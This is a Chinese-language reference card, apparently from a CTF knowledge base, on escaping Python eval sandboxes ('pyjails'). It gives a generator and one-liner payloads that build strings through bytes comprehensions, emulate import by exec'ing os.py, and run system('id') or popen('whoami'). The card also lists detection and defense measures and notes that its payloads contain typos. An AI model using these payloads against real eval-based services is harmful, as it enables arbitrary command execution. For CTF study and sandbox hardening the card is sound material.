---
id: binary-pwn-sandbox-escape-pyjail-bytes-comprehension-common-exp
title: pyjail 全符号封禁通解：bytes 嵌套推导按码点造任意字符串，dict(name=1) 造标识符，读取 os.py 源码 exec 模拟 import
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: pyjail-bytes-comprehension-common-exp
aliases:
- pyjail 通解
- bytes 推导造串
- dict(os=1) 造标识符
- 模拟 import
- os.py 源码 exec
- 无引号无逗号 payload
tags:
- python
- pyjail
- sandbox-escape
- eval
- bytes
- list-comprehension
- import-bypass
- ctf
cve: []
severity: medium
confidence: low
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V744
  verified_at: '2026-11-14T09:38:22+08:00'
  notes: 已对照原文核对（本篇无图）：bytes 嵌套推导按码点造串（i==k and j==ord(ch) 的 or 链，生成器修正了原文变量命名）、list(dict(os=1))[0] 造标识符、str(__import__('os'))[19:-2] 取路径、list(open(path)) 迭代源码、bytes([ord(j)...]) 交 exec 的模拟 import，均与原文一致；修正版与原文变体均通过 compile 语法检查（原文 [19:-2] 后的多余括号由 for(i)in( 自带括号平衡，非笔误；真正的笔误是生成器变量 j 与排版）。原文未贴具体赛题成功结果、部分 payload 有排版/括号缺失，卡片 confidence low 并在 PoC 后如实注明。两段技巧对应原文不同过滤设定（探索1 禁引号/+/逗号/点号/关键字；探索2 为 if 被 ban），卡片'利用步骤 4'已区分，需读者按目标过滤面选用。无 affected_versions。与 pyjail-string-token-filter-bypass 等既有卡为不同原语组合，dedup 判 related 新卡成立；dup-scan.json 无涉及本卡 pair；引用卡均存在。
---

## 一句话结论

面对同时过滤引号、`+`、`,`、`.` 以及 `__`/`exec`/`str`/`import` 等关键字的 `eval` 沙箱，可以用 `bytes([j for i in range(N) for j in range(256) if i==k and j==c or ...])` 这种嵌套推导在没有引号、加号和逗号的情况下按码点拼出任意字符串再交给 `eval`；需要 import 时用 `list(dict(os=1))[0]` 生成标识符字符串，`str(__import__(...))` 取模块路径后 `list(open(path))` 按行读取源码、`bytes([ord(j) ...])` 转回字节交给 `exec`，即「模拟 import」。

## 原理

- **嵌套推导绕过标点**：列表推导的语法只需 `for`、`in`、`if`、`and`、`or`、空格与括号，不需要逗号；`bytes([j for i in range(N) for j in range(256) if i==0 and j==119 or i==1 and j==104 ...])` 外层按目标字符串的每个位置 `i` 迭代，内层枚举 0–255，用 `if` 选中该位置的码点 `ord(ch)`，最终生成与目标字符串完全一致的字节串。整个过程不需要引号（不写字面量）、`+`（不拼接）、`,`（不写元组/多参数）、`.`（不访问属性）。
- **bytes 的语义**：`bytes(iterable_of_ints)` 把整数序列变为不可变字节串，作为 `eval` 的输入正好是一条新源码；因此只要能把 `__import__("os").system("id")` 这类目标文本按码点生成出来，就绕过了对源码文本的黑名单。
- **标识符即字符串**：`list(dict(os=1))[0]` 利用关键字参数名生成字符串 `'os'`，不需要引号；同理可造其它标识符。这是构造模块名/函数名的稳定手段。
- **取模块路径**：`str(__import__("os"))` 的形式为 `<module 'os' from '/path/to/os.py'>`，用 `[19:-2]` 之类的切片截出模块源文件路径（切片位置依赖具体输出格式，需按目标 Python 调整）。
- **模拟 import**：`open(path)` 返回的 `TextIOWrapper` 是可迭代对象，`list(open(path))` 得到按行的源码列表；`bytes([ord(j) for i in list(open(path)) for j in i])` 把源码逐字符转回字节串，再交给 `exec` 执行，相当于手动实现了一次 import，从而绕开对 `import`/`__import__` 关键字的文本层过滤。
- **表达式续接**：需要在执行完构造的代码后继续使用结果时，可用 `[str][bool(exec(...))](...)` 这类技巧——先执行 `exec`，再用其结果作下标取后续对象，避免 `exec` 返回 None 导致整个表达式失败。
- **过滤变体**：`==` 被禁时用 `in` 替代；空格被禁时用 `[]`/`()` 分组；数字被禁时用 `len([])`、`int(bool([]))`、`~0` 等生成。

## 触发条件

- 目标为基于 `eval`/`exec` 的 Python 沙箱（pyjail），对源码文本做字符/关键字黑名单（如禁引号、加号、逗号、点号、`__`、`exec`、`str`、`import`）。
- 执行环境仍暴露 `bytes`、`range`、`dict`、`list`、`open`、`ord`、`exec`/`eval` 等内建（或被过滤后仍可获得）。
- 目标 Python 版本与 `str(module)` 输出格式、`open` 的迭代行为与载荷假设一致。

## 利用步骤

1. 枚举被过滤的字符与关键字（引号、`+`、`,`、`.`、`__`、`exec`、`str`、`import` 等），确定可用的语法元素。
2. 先写目标源码字符串（如 `__import__("os").system("id")`），用脚本生成嵌套推导式：
   `bytes([j for i in range(N) for j in range(256) if i==k and j==ord(ch) or ...])`。
3. 用 `eval(<bytes 表达式>)` 执行生成的字符串；若空格被禁，改用 `[j][0]`、`[range(N)][0]` 等下标形式。
4. 若 `if`/普通字面量不可用，改用「模拟 import」：`list(dict(os=1))[0]` 造 `'os'`，`str(__import__(...))` 取 os.py 路径，`list(open(path))` 读源码，`bytes([ord(j) for i in ... for j in i])` 还原后交 `exec`。
5. 需要续接表达式时用 `[str][bool(exec(...))](...)` 形式；验证 `id`/`whoami` 输出或写文件。

## PoC

```python
# 通用生成器：目标字符串 -> 无引号/无加号/无逗号的 bytes 推导
exp = '__import__("os").system("id")'
payload = f"eval(bytes([j for i in range({len(exp)}) for j in range(256) if " \
          + " or ".join([f"i=={i} and j=={ord(ch)}" for i, ch in enumerate(exp)]) \
          + "]))"
print(payload)
```

```python
# 模拟 import：读取 os.py 源码后重新编码执行（路径切片需按版本调整）
exec(bytes([ord(j) for i in list(open(str(__import__(list(dict(os=1))[0]))[19:-2])) for j in i]))
```

```python
# 原文变体：续接表达式执行命令
[str][bool(exec(bytes([ord(j)for(i)in(list(open(str(__import__(list(dict(os=1))[0]))[19:-2])))for(j)in(i)])))](list(popen(list(dict(whoami=1))[0]))[0])
```

原文为学习笔记中的「通解探索」，生成的 payload 存在排版/括号缺失等笔误，且未贴出在具体赛题上的成功执行结果，confidence 标 low。

## 变体与关联

- 关联卡片：[[binary-pwn-sandbox-escape-pyjail-string-token-filter-bypass]]（字符串/符号黑名单的基础原语映射：getattr、bytes([...]).decode()、list+dict 造串、运算符替换）。
- 关联卡片：[[binary-pwn-sandbox-escape-python-eval-filter-bypass]]（Unicode/NFKC 与 exec/compile 突破单表达式限制的另一路线）。
- 变体：数字过滤时用 `len([])`/`~0` 造数，空格过滤时用下标/括号分组，`==` 过滤时用 `in`。

## 检测与防御

- 检测：沙箱输入中出现 `bytes(` + 嵌套 `for`/`if`、`dict(` 关键字参数、`open(` 与模块路径切片、`exec(` 二次执行等特征；异常的超长单行表达式。
- 防御：不要用黑名单 + eval；使用 AST 白名单（禁用推导式/属性访问/调用）或真正的隔离进程/容器；限制内建（不含 bytes/open/exec），并加审计钩子。
